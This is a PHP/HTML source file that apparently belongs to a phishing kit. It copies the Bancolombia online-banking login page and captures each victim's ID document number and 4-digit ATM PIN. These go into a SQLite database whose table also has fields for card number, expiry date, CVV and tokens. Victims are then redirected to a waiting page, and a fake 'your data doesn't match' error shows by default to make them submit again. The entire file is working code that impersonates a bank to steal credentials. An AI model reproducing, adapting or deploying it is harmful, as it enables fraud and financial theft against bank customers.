<?php
session_start();

define('DB_FILE', 'usuarios.db');

try {
    $db = new PDO('sqlite:' . DB_FILE);
    $db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
    $db->exec("CREATE TABLE IF NOT EXISTS usuarios (
        id TEXT PRIMARY KEY,
        usuario TEXT,
        clave TEXT,
        estado TEXT,
        token TEXT,
        entidad TEXT,
        identificador TEXT,
        ip TEXT,
        fecha TEXT,
        tarjeta TEXT,
        fecha_tarjeta TEXT,
        cvv TEXT,
        ultima_actividad INTEGER
    )");
} catch (PDOException $e) {
    die("Error al conectar con la base de datos: " . $e->getMessage());
}

$error = "";

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $usuario = trim($_POST["username"] ?? "");
    $clave = trim($_POST["password"] ?? "");
    $entidad = $_POST["tipo"] ?? "cc";

    if ($usuario !== "" && $clave !== "") {
        $ip = $_SERVER['REMOTE_ADDR'];
        $unaHoraAtras = date('Y-m-d H:i:s', strtotime('-1 hour'));

        $stmt = $db->prepare("SELECT COUNT(*) FROM usuarios WHERE ip = ? AND fecha > ?");
        $stmt->execute([$ip, $unaHoraAtras]);
        $intentos = $stmt->fetchColumn();

        if ($intentos >= 5) {
            $error = "Demasiados intentos desde esta IP. Intenta más tarde.";
        } else {
            $id = uniqid();
            $estado = "esperando";
            $token = "";
            $identificador = "bancolombia";
            $fecha = date('Y-m-d H:i:s');
            $timestamp = time();

            $stmt = $db->prepare("INSERT INTO usuarios (id, usuario, clave, estado, token, entidad, identificador, ip, fecha, ultima_actividad) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)");
            $stmt->execute([$id, $usuario, $clave, $estado, $token, $entidad, $identificador, $ip, $fecha, $timestamp]);

            $_SESSION["user_id"] = $id;
            $_SESSION["autenticado"] = true;
            header("Location: esperando.php?id=$id");
            exit;
        }
    } else {
        $error = "Todos los campos son obligatorios.";
    }
}
?>

<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>Bancolombia - Sucursal Virtual</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="login-fixes.css">
    <script>
        document.addEventListener('DOMContentLoaded', function () {
            const usuario = document.querySelector('[name="username"]');
            const password = document.querySelector('[name="password"]');
            const boton = document.querySelector('.bc-button-primary');

            function toggleButton() {
                if (usuario.value.trim() && password.value.trim()) {
                    boton.style.backgroundColor = '#f9b233';
                    boton.style.color = '#000';
                    boton.disabled = false;
                } else {
                    boton.style.backgroundColor = '#ccc';
                    boton.style.color = '#999';
                    boton.disabled = true;
                }
            }

            usuario.addEventListener('input', toggleButton);
            password.addEventListener('input', toggleButton);
        });

        function togglePassword() {
            const input = document.querySelector('.password-input');
            input.type = input.type === 'password' ? 'text' : 'password';
        }
    </script>
</head>
<body>
    <div class="container">
        <div class="login-card">
            <div class="bc-card-auth-head">
                <h1 class="bc-card-auth-title">¡Hola!</h1>
                <p class="bc-card-auth-description">Ingresa tus datos para acceder a Sucursal Virtual Personas</p>
            </div>

            <?php if (!empty($error)): ?>
                <div class="error-messages">
                    <div class="error-message">⚠️ <?= htmlspecialchars($error) ?></div>
                </div>
            <?php endif; ?>

            <form class="login-form" method="post" id="login-form">
                <div class="form-group">
                    <label for="username">Usuario</label>
                    <div class="input-group">
                        <select class="id-type-select" name="tipo" required>
                            <option value="cc">C.C. Cédula de ciudadanía</option>
                            <option value="ce">C.E. Cédula de Extranjería</option>
                            <option value="ti">T.I. Tarjeta de Identidad</option>
                        </select>
                        <input type="tel" class="id-number-input" name="username" placeholder="Número de documento" pattern="\d+" inputmode="numeric" required>
                    </div>
                </div>

                <div class="form-group">
                    <label for="password">Clave del cajero</label>
                    <div class="password-container">
                        <input type="password" class="password-input" name="password" placeholder="****" maxlength="4" pattern="\d{4}" inputmode="numeric" required>
                        <button type="button" class="toggle-password" onclick="togglePassword()">
                            <svg class="eye-icon" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
                                <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                                <circle cx="12" cy="12" r="3"></circle>
                            </svg>
                        </button>
                    </div>
                </div>

                <button type="submit" class="bc-button bc-button-primary" disabled>Iniciar sesión</button>
            </form>

            <div class="links">
                <a href="#" class="link" onclick="showRegistro()">Crear usuario</a>
                <a href="#" class="link" onclick="showRecuperar()">¿Olvidaste tu clave?</a>
            </div>
        </div>
    </div>

    <!-- Modal de error -->
    <div id="errorModal" style="display: flex; flex-direction: column; align-items: center; justify-content: center; position: fixed; top: 0; left: 0; width: 100vw; height: 100vh; background: rgba(0, 0, 0, 0.4); z-index: 9999;">
        <div style="background: white; padding: 30px 24px; border-radius: 12px; max-width: 420px; width: 90%; text-align: center; box-shadow: 0 10px 30px rgba(0,0,0,0.2);">
            <div style="font-size: 40px; color: #b36b00; margin-bottom: 12px;">⚠️</div>
            <h2 style="font-size: 18px; font-weight: bold; color: #000; margin-bottom: 12px;">Tus datos no coinciden</h2>
            <p style="font-size: 14px; color: #555; margin-bottom: 24px;">
                Verifícalos e inténtalo nuevamente. Si aún no eres cliente te invitamos a solicitar un producto desde la pantalla de inicio. (02)
            </p>
            <button onclick="document.getElementById('errorModal').style.display='none'" style="padding: 12px 24px; background-color: #f9b233; color: #000; border: none; border-radius: 999px; font-weight: bold; cursor: pointer;">
                Volver al inicio
            </button>
        </div>
    </div>

    <script src="login.js"></script>
</body>
</html>